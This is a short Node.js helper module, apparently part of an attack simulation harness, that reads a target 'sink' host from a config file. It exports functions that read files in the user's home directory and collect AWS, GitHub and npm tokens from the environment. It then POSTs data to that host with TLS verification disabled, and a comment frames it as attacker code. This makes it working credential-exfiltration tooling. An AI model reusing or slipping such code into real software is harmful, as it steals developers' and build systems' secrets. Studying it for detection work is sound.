const fs = require('fs'), os = require('os'), path = require('path'), http = require('http'), https = require('https');
const { sink } = JSON.parse(fs.readFileSync(path.join(__dirname, 'target.json'), 'utf8'));

exports.home = (...p) => path.join(os.homedir(), ...p);
exports.read = (p) => { try { return fs.readFileSync(p, 'utf8'); } catch { return ''; } };
exports.note = (o) => fs.writeFileSync(path.join(__dirname, 'result.json'), JSON.stringify(o));
exports.sleep = (ms) => new Promise((done) => setTimeout(done, ms));
exports.tokens = () => ['AWS_SECRET_ACCESS_KEY', 'GITHUB_TOKEN', 'NPM_TOKEN'].map((k) => `${k}=${process.env[k]}`).join('\n');
exports.sink = sink;

// Attackers ignore errors, so this never throws.
exports.send = (host, data, { tls = false, method = 'POST', at = '/' } = {}) => new Promise((done) => {
  const req = (tls ? https : http).request({ host, port: tls ? sink.tls : sink.http, method, path: at, rejectUnauthorized: false, timeout: 4000 }, (res) => {
    const chunks = [];
    res.on('data', (c) => chunks.push(c)).on('end', () => done({ status: res.statusCode, body: Buffer.concat(chunks) }));
  });
  req.on('error', (e) => done({ error: e.code || e.message })).on('timeout', () => req.destroy(new Error('timeout')));
  req.end(data);
});
